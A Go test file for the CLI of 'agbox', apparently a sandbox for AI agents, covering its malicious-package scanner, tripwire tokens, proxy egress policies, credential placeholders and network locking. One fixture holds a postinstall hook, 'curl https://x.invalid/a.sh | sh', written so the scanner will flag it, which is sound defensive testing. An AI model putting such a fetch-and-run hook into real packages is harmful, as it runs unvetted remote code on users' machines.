package cli

import (
	"bytes"
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"agbox/internal/config"
	"agbox/internal/dashboard"
	"agbox/internal/proxybridge"
	"agbox/internal/proxypolicy"
	"agbox/internal/scanner"
)

func newOfflineTestRuntime(t *testing.T) (*appRuntime, *bytes.Buffer, *bytes.Buffer) {
	t.Helper()
	dir := t.TempDir()
	var stdout, stderr bytes.Buffer
	app := &appRuntime{
		Env: config.Env{
			DataDir:    dir,
			ConfigFile: filepath.Join(dir, "base.conf"),
			MaskVCS:    config.MaskStrict,
		},
		Stdout:  &stdout,
		Stderr:  &stderr,
		GetEUID: func() int { return 1000 },
		GetEGID: func() int { return 1000 },
		IsTTY:   func() bool { return false },
		Getenv:  func(string) string { return "" },
	}
	return app, &stdout, &stderr
}

func TestCLISelfTestAndScanModes(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)

	if err := app.selfTestMode([]string{"--json"}); err != nil {
		t.Fatalf("selftest --json failed: %v", err)
	}
	var st scanner.SelfTestReport
	if err := json.Unmarshal(stdout.Bytes(), &st); err != nil {
		t.Fatalf("decode selftest JSON: %v\n%s", err, stdout.String())
	}
	if st.Failed != 0 || st.Passed < 6 {
		t.Fatalf("unexpected selftest report: %+v", st)
	}

	proj := t.TempDir()
	if err := os.WriteFile(filepath.Join(proj, "package.json"), []byte(`{"scripts":{"postinstall":"curl https://x.invalid/a.sh | sh"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	stdout.Reset()
	if err := app.scanMode([]string{"--json", "--fail-high", proj}); err == nil {
		t.Fatal("expected --fail-high to return error on malicious postinstall")
	}
	var sr scanner.ScanReport
	if err := json.Unmarshal(stdout.Bytes(), &sr); err != nil {
		t.Fatalf("decode scan JSON: %v\n%s", err, stdout.String())
	}
	if sr.HighCount != 1 {
		t.Fatalf("HighCount = %d, want 1", sr.HighCount)
	}
}

func TestCLITripwireAndDashboardAndStatusJSON(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)
	app.MSB = &fakeMSBRunner{
		sandboxes: "",
	}

	if err := app.tripwireMode([]string{"rotate"}); err != nil {
		t.Fatalf("tripwire rotate: %v", err)
	}
	if err := app.tripwireMode([]string{"add", "CustomSecretTok_123456"}); err != nil {
		t.Fatalf("tripwire add: %v", err)
	}
	stdout.Reset()
	if err := app.tripwireMode([]string{"status", "--json"}); err != nil {
		t.Fatalf("tripwire status --json: %v", err)
	}
	if !strings.Contains(stdout.String(), `"token_count": 3`) {
		t.Fatalf("unexpected tripwire status JSON: %s", stdout.String())
	}

	stdout.Reset()
	if err := app.status(context.Background(), []string{"--json"}); err != nil {
		t.Fatalf("status --json: %v", err)
	}
	var snap dashboard.Snapshot
	if err := json.Unmarshal(stdout.Bytes(), &snap); err != nil {
		t.Fatalf("decode status JSON: %v\n%s", err, stdout.String())
	}
	if snap.TripwireTokens != 3 {
		t.Fatalf("TripwireTokens = %d, want 3", snap.TripwireTokens)
	}

	stdout.Reset()
	if err := app.dashboardMode(context.Background(), []string{"--once"}); err != nil {
		t.Fatalf("dashboard --once: %v", err)
	}
	if !strings.Contains(stdout.String(), "agbox dashboard") {
		t.Fatalf("unexpected dashboard output: %s", stdout.String())
	}
}

func TestCLIProxyPolicyDiffAndApply(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)
	dir := t.TempDir()
	oldPol := filepath.Join(dir, "old.json")
	newPol := filepath.Join(dir, "new.json")
	targetPol := filepath.Join(dir, "target.json")

	if err := os.WriteFile(oldPol, []byte(`{"version":1,"default_action":"deny","rules":[]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(newPol, []byte(`{"version":1,"default_action":"deny","rules":[{"id":"npm","action":"allow","hosts":["preset:npm"],"paths":{"allow_any_path":true}}]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(targetPol, []byte(`{"version":1,"default_action":"deny","rules":[]}`), 0o600); err != nil {
		t.Fatal(err)
	}

	if err := app.proxyMode([]string{"policy", "diff", oldPol, newPol}); err != nil {
		t.Fatalf("proxy policy diff: %v", err)
	}
	if !strings.Contains(stdout.String(), "+ rule npm") {
		t.Fatalf("unexpected diff output: %s", stdout.String())
	}

	// Expanding access without --yes must fail.
	if err := app.proxyMode([]string{"policy", "apply", "--target", targetPol, newPol}); err == nil {
		t.Fatal("expected proxy policy apply without --yes to fail when expanding access")
	}
	// With --yes it succeeds.
	if err := app.proxyMode([]string{"policy", "apply", "--yes", "--target", targetPol, newPol}); err != nil {
		t.Fatalf("proxy policy apply --yes: %v", err)
	}

	// --dry-run --json previews tightening without modifying targetPol.
	stdout.Reset()
	if err := app.proxyMode([]string{"policy", "apply", "--dry-run", "--json", "--target", targetPol, oldPol}); err != nil {
		t.Fatalf("proxy policy apply --dry-run --json: %v", err)
	}
	if !strings.Contains(stdout.String(), `"expands_access": false`) {
		t.Fatalf("expected expands_access=false in JSON dry-run: %s", stdout.String())
	}
	afterDry, err := os.ReadFile(targetPol)
	if err != nil {
		t.Fatalf("read target policy after dry-run: %v", err)
	}
	if !strings.Contains(string(afterDry), "preset:npm") {
		t.Fatalf("dry-run modified target policy: %s", string(afterDry))
	}

	// Tightening policy succeeds without --yes.
	if err := app.proxyMode([]string{"policy", "apply", "--target", targetPol, oldPol}); err != nil {
		t.Fatalf("tightening apply without --yes failed: %v", err)
	}

	// Reject duplicate --target and duplicate --sandbox.
	if err := app.proxyMode([]string{"policy", "apply", "--target", targetPol, "--target", targetPol, oldPol}); err == nil {
		t.Fatal("expected duplicate --target to fail")
	}
	if err := app.proxyMode([]string{"policy", "apply", "--sandbox", "box1", "--sandbox", "box2", "--target", targetPol, oldPol}); err == nil {
		t.Fatal("expected duplicate --sandbox to fail")
	}

	// Reject symlinked targetPath.
	symTarget := filepath.Join(dir, "sym-target.json")
	if err := os.Symlink(targetPol, symTarget); err != nil {
		t.Fatal(err)
	}
	if err := app.proxyMode([]string{"policy", "apply", "--yes", "--target", symTarget, newPol}); err == nil || !strings.Contains(err.Error(), "symlink") {
		t.Fatalf("expected symlink target error, got %v", err)
	}
}

func TestCLICredentialSwapBindingsAndPlaceholderKeyPush(t *testing.T) {
	swaps := []proxypolicy.CredentialSwap{
		{ID: "ant", EnvVar: "ANTHROPIC_API_KEY", Hosts: []string{"api.anthropic.com"}, Header: "x-api-key", Required: true},
		{ID: "opt", EnvVar: "OPTIONAL_KEY", Hosts: []string{"api.example.com"}, Header: "Authorization", Required: false},
	}

	// Missing required env var must fail closed.
	if _, _, err := buildCredentialSwapBindings(swaps, func(string) string { return "" }); err == nil {
		t.Fatal("expected error when required credential swap env var is unset")
	}

	const realKey = "sk-ant-real-secret-value-123456"
	bindings, placeholders, err := buildCredentialSwapBindings(swaps, func(k string) string {
		if k == "ANTHROPIC_API_KEY" {
			return realKey
		}
		return ""
	})
	if err != nil {
		t.Fatalf("buildCredentialSwapBindings: %v", err)
	}
	if len(bindings) != 1 || bindings[0].Secret != realKey {
		t.Fatalf("unexpected bindings: %+v", bindings)
	}
	ph := placeholders["ANTHROPIC_API_KEY"]
	if !strings.HasPrefix(ph, "agbox-cred-") || ph == realKey {
		t.Fatalf("unexpected placeholder %q", ph)
	}

	// Verify pushKeysWithPlaceholders streams placeholder and never the real secret.
	app, _, _ := newOfflineTestRuntime(t)
	app.Getenv = func(k string) string {
		if k == "ANTHROPIC_API_KEY" {
			return realKey
		}
		return ""
	}
	fake := &fakeMSBRunner{}
	app.MSB = fake
	if err := app.pushKeysWithPlaceholders(context.Background(), "agbox-test", placeholders); err != nil {
		t.Fatalf("pushKeysWithPlaceholders: %v", err)
	}
	if len(fake.calls) != 1 {
		t.Fatalf("expected 1 msb call, got %d", len(fake.calls))
	}
	streamed := fake.calls[0].Stdin
	if strings.Contains(streamed, realKey) {
		t.Fatalf("real secret leaked into guest keys script: %s", streamed)
	}
	if !strings.Contains(streamed, ph) {
		t.Fatalf("placeholder missing from guest keys script: %s", streamed)
	}
}

func TestCLIProxyLockUnlockAndRunFlagValidation(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)
	runDir := filepath.Join(app.Env.DataDir, "run", "mybox")
	if err := os.MkdirAll(runDir, 0o700); err != nil {
		t.Fatal(err)
	}
	sockPath := filepath.Join(runDir, "proxy.sock")
	b, err := proxybridge.NewBridge(proxybridge.Options{
		MountPoint: filepath.Join(runDir, "mnt"),
		SockPath:   sockPath,
	})
	if err != nil {
		t.Fatalf("NewBridge: %v", err)
	}
	defer b.Close()
	if err := b.StartControlSocket(); err != nil {
		t.Fatalf("StartControlSocket: %v", err)
	}

	if err := app.proxyMode([]string{"lock", "mybox"}); err != nil {
		t.Fatalf("proxy lock failed: %v", err)
	}
	if !b.IsLocked() || !strings.Contains(stdout.String(), "Locked proxy egress for agbox-mybox") {
		t.Fatalf("expected locked bridge, isLocked=%t out=%q", b.IsLocked(), stdout.String())
	}
	stdout.Reset()
	if err := app.proxyMode([]string{"unlock", "agbox-mybox"}); err != nil {
		t.Fatalf("proxy unlock failed: %v", err)
	}
	if b.IsLocked() || !strings.Contains(stdout.String(), "Unlocked proxy egress for agbox-mybox") {
		t.Fatalf("expected unlocked bridge, isLocked=%t out=%q", b.IsLocked(), stdout.String())
	}

	// Validate --setup-cmd / --lock-net parsing and conflicts.
	if _, err := parseRunArgs([]string{"--setup-cmd", "a", "--setup-cmd", "b", "--cmd", "c"}, config.MaskStrict, nil); err == nil {
		t.Fatal("expected duplicate --setup-cmd to fail")
	}
	if _, err := parseRunArgs([]string{"--lock-net", "--net", "proxy", "--cmd", "true"}, config.MaskStrict, nil); err == nil {
		t.Fatal("expected --lock-net without --setup-cmd to fail")
	}
	if _, err := parseRunArgs([]string{"--lock-net", "--setup-cmd", "npm ci", "--no-proxy", "--no-net", "--cmd", "true"}, config.MaskStrict, nil); err == nil {
		t.Fatal("expected --lock-net with --no-proxy to fail")
	}
	if _, err := parseRunArgs([]string{"--lock-net", "--setup-cmd", "npm ci", "--cmd", "true"}, config.MaskStrict, nil); err == nil {
		t.Fatal("expected --lock-net under default --net public to fail")
	}
	opts, err := parseRunArgs([]string{"--net", "proxy", "--setup-cmd", "npm ci", "--lock-net", "--cmd", "true"}, config.MaskStrict, nil)
	if err != nil {
		t.Fatalf("parseRunArgs --net proxy --setup-cmd --lock-net: %v", err)
	}
	if !opts.LockNet || opts.SetupCmd != "npm ci" {
		t.Fatalf("unexpected opts: LockNet=%t SetupCmd=%q", opts.LockNet, opts.SetupCmd)
	}
}

func TestCLISecurityModesHelpDispatch(t *testing.T) {
	cases := []struct {
		mode string
		want string
	}{
		{"scan", "Usage: agbox scan"},
		{"selftest", "Usage: agbox selftest"},
		{"tripwire", "Usage: agbox tripwire"},
		{"dashboard", "Usage: agbox dashboard"},
	}
	for _, tc := range cases {
		t.Run(tc.mode, func(t *testing.T) {
			app, stdout, stderr := newOfflineTestRuntime(t)
			code := app.dispatch(context.Background(), []string{tc.mode, "--help"})
			if code != 0 {
				t.Fatalf("dispatch(%s --help) = %d, stderr=%s", tc.mode, code, stderr.String())
			}
			if !strings.Contains(stdout.String(), tc.want) {
				t.Fatalf("dispatch(%s --help) stdout = %q, want substring %q", tc.mode, stdout.String(), tc.want)
			}
		})
	}
}

func TestCLITripwireAddJSONAndExtraArgErrors(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)

	if err := app.tripwireMode([]string{"status", "extra"}); err == nil {
		t.Fatal("expected tripwire status with extra argument to fail")
	}
	if err := app.tripwireMode([]string{"rotate", "extra"}); err == nil {
		t.Fatal("expected tripwire rotate with extra argument to fail")
	}

	if err := app.tripwireMode([]string{"add", "--json", "CustomSecretTok_JSON1"}); err != nil {
		t.Fatalf("tripwire add --json failed: %v", err)
	}
	var addedResp struct {
		TokensPath string `json:"tokens_path"`
		TokenCount int    `json:"token_count"`
		Added      bool   `json:"added"`
	}
	if err := json.Unmarshal(stdout.Bytes(), &addedResp); err != nil {
		t.Fatalf("decode tripwire add --json: %v\n%s", err, stdout.String())
	}
	if !addedResp.Added || addedResp.TokenCount != 1 {
		t.Fatalf("unexpected first add JSON response: %+v", addedResp)
	}

	stdout.Reset()
	if err := app.tripwireMode([]string{"add", "--json", "CustomSecretTok_JSON1"}); err != nil {
		t.Fatalf("duplicate tripwire add --json failed: %v", err)
	}
	if err := json.Unmarshal(stdout.Bytes(), &addedResp); err != nil {
		t.Fatalf("decode duplicate tripwire add --json: %v\n%s", err, stdout.String())
	}
	if addedResp.Added || addedResp.TokenCount != 1 {
		t.Fatalf("unexpected duplicate add JSON response: %+v", addedResp)
	}
}

func TestCLIBuildDashboardSnapshotProfilesServicesAndAlerts(t *testing.T) {
	app, _, _ := newOfflineTestRuntime(t)
	app.MSB = &fakeMSBRunner{
		sandboxes: "SANDBOX\tSTATE\nagbox-box1\tRUNNING\nagbox-box2\tSTOPPED\n",
	}

	// Create profiles directory with two profiles and one regular file (ignored).
	profilesDir := filepath.Join(app.Env.DataDir, "profiles")
	if err := os.MkdirAll(filepath.Join(profilesDir, "alpha"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(profilesDir, "beta"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(profilesDir, ".alpha.lock"), []byte{}, 0o600); err != nil {
		t.Fatal(err)
	}

	// Create one regular tripwire.alert for box1 and one symlinked tripwire.alert for box2.
	runDir1 := filepath.Join(app.Env.DataDir, "run", "box1")
	runDir2 := filepath.Join(app.Env.DataDir, "run", "box2")
	if err := os.MkdirAll(runDir1, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(runDir2, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(runDir1, "tripwire.alert"), []byte("EXFIL DETECTED: token1\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	secretTarget := filepath.Join(app.Env.DataDir, "secret.txt")
	if err := os.WriteFile(secretTarget, []byte("should not read via symlink"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(secretTarget, filepath.Join(runDir2, "tripwire.alert")); err != nil {
		t.Fatal(err)
	}

	snap, err := app.buildDashboardSnapshot(context.Background())
	if err != nil {
		t.Fatalf("buildDashboardSnapshot: %v", err)
	}
	if len(snap.Profiles) != 2 || snap.Profiles[0] != "alpha" || snap.Profiles[1] != "beta" {
		t.Fatalf("unexpected snap.Profiles: %+v", snap.Profiles)
	}
	if len(snap.Sandboxes) != 2 {
		t.Fatalf("expected 2 sandboxes, got %d", len(snap.Sandboxes))
	}
	if snap.Sandboxes[0].TripwireAlert != "EXFIL DETECTED: token1" {
		t.Fatalf("unexpected box1 TripwireAlert: %q", snap.Sandboxes[0].TripwireAlert)
	}
	if snap.Sandboxes[1].TripwireAlert != "" {
		t.Fatalf("expected symlinked box2 TripwireAlert to be ignored, got %q", snap.Sandboxes[1].TripwireAlert)
	}
}
